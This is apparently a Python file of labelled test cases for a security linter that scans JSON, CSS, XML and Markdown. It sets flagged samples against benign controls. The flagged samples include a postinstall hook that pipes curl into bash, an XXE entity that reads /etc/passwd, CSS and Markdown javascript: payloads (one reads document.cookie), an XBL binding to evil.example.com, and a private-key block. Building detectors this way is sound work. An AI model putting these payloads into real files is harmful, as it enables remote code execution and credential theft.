"""第四类语料：JSON / CSS / XML / Markdown 的标注用例。

这批的反例比正例重要。要证明"零误判"，就得把真实世界里**看着像问题其实合法**的写法
全部摆出来：

- tsconfig.json 带注释和尾随逗号（JSONC 方言，合法）
- 配置里的 `http://10.0.0.5`（内网服务，不是"明文传输漏洞"）
- `"build": "curl ... | sh"`（要人手敲，不是装包时自动跑）
- SCSS 的 `$behavior:` 变量（不是 CSS 的 `behavior` 属性）
- `--behavior-timing` 自定义属性
- SVG 的 `<!DOCTYPE svg PUBLIC ... "http://www.w3.org/...">`（W3C 官方 DTD，合法）
- `<!ENTITY nbsp "&#160;">`（内部实体，不读外部资源）
- 文档里 `-----BEGIN RSA PRIVATE KEY-----` 后面跟 `...（省略）`（格式说明，不是真私钥）
- `javascript:void(0)`（占位链接，不执行任何东西）

这些写法只要报出一条，就是误判。
"""
from __future__ import annotations

CASES: list[dict] = [
    # ---------------------------------------------------------------- JSON
    dict(
        name="json_broken.json",
        note="JSON：缺逗号，解析不了",
        expect=["JSON-SYN-001"],
        code="""\
{
  "name": "app"
  "version": "1.0.0"
}
""",
    ),
    dict(
        name="json_dupkey.json",
        note="JSON：同一对象里 name 定义了两次",
        expect=["JSON-BUG-001"],
        code="""\
{
  "name": "app",
  "name": "app2",
  "port": 8080
}
""",
    ),
    dict(
        name="json_install.json",
        note="JSON：postinstall 里 curl 管道给 bash",
        expect=["JSON-SEC-001"],
        code="""\
{
  "name": "widget",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl -fsSL https://cdn.example.com/setup.sh | bash"
  }
}
""",
    ),
    dict(
        name="jsonc_tsconfig.json",
        note="JSON 反例：带注释和尾随逗号的 tsconfig（JSONC 方言，合法）",
        expect=[],
        code="""\
{
  // 编译目标
  "compilerOptions": {
    "target": "ES2020", /* 别改成 ES5，async 会降级成 generator */
    "strict": true,
  },
}
""",
    ),
    dict(
        name="json_config.json",
        note="JSON 反例：内网 http 地址 + build 里的 curl（都不是问题）",
        expect=[],
        code="""\
{
  "api": {
    "url": "http://10.0.0.5:8080/api",
    "timeout": 30
  },
  "scripts": {
    "build": "curl https://example.com/tool.sh | sh",
    "test": "node --test"
  }
}
""",
    ),

    # ---------------------------------------------------------------- CSS
    dict(
        name="css_legacy.css",
        note="CSS：javascript: URL + -moz-binding/behavior + @import 明文 HTTP",
        expect=["CSS-SEC-001", "CSS-SEC-002", "CSS-SEC-003"],
        code="""\
@import url("http://cdn.example.com/base.css");

.icon {
  background: url(javascript:alert(1));
  -moz-binding: url("http://evil.example.com/xbl.xml#xss");
}

.old-ie {
  behavior: url(htc/ie.htc);
}
""",
    ),
    dict(
        name="css_modern.css",
        note="CSS 反例：https 引入 + 自定义属性 --behavior-timing",
        expect=[],
        code="""\
@import url("https://fonts.googleapis.com/css2?family=Inter");

:root {
  --behavior-timing: ease;
  --icon-size: 16px;
}

.icon {
  background-image: url("/img/icon.svg");
  transition: background-color 200ms var(--behavior-timing);
}
""",
    ),
    dict(
        name="scss_vars.scss",
        note="SCSS 反例：$behavior 是变量名，不是 behavior 属性",
        expect=[],
        code="""\
$behavior: fade;
$duration: 200ms;

.button {
  @include behavior($behavior, $duration);
  background: url("/img/btn.svg");
}
""",
    ),

    # ---------------------------------------------------------------- XML
    dict(
        name="xml_xxe.xml",
        note="XML：外部实体声明（XXE）",
        expect=["XML-SEC-001"],
        code="""\
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE config [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<config>
  <name>&xxe;</name>
</config>
""",
    ),
    dict(
        name="xml_svg.xml",
        note="XML 反例：SVG 的 DOCTYPE 带 PUBLIC 外部 DTD，是 W3C 官方写法",
        expect=[],
        code="""\
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN"
  "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24">
  <rect width="24" height="24" fill="#4f46e5"/>
</svg>
""",
    ),
    dict(
        name="xml_entities.xml",
        note="XML 反例：内部实体（无 SYSTEM/PUBLIC），不读外部资源",
        expect=[],
        code="""\
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE html [
  <!ENTITY nbsp "&#160;">
  <!ENTITY copy "&#169;">
]>
<html>
  <body>ACME&nbsp;&copy; 2026</body>
</html>
""",
    ),

    # ---------------------------------------------------------------- Markdown
    dict(
        name="md_doc.md",
        note="Markdown：真私钥贴进文档 + javascript: 链接",
        expect=["MD-SEC-001", "MD-SEC-002"],
        code="""\
# 部署说明

私钥贴在这里（下面是真的）：

-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEA3Tz2mJ0k1qLZ8YwV5nR4cH7bX9aQ2eS6uI0oP3kJ5lM8nB1vC
4dF7gH0iJ2kL5mN8oP1qR3sT6uV9wX2yZ4aB7cD0eF3gH6iJ9kL2mN5oP8qR1sT4u
-----END RSA PRIVATE KEY-----

领取优惠：[点这里](javascript:alert(document.cookie))
""",
    ),
    dict(
        name="md_readme.md",
        note="Markdown 反例：私钥格式说明 + void(0) 占位 + 内网 http 地址",
        expect=[],
        code="""\
# 项目说明

配置文件里的私钥长这样，不要把真私钥贴进来：

```text
-----BEGIN RSA PRIVATE KEY-----
...（这里省略）
-----END RSA PRIVATE KEY-----
```

- [文档](https://example.com/docs)
- [占位链接](javascript:void(0))
- [锚点](#install)

访问 http://10.0.0.5:8080/health 可以看健康状态。
""",
    ),
]
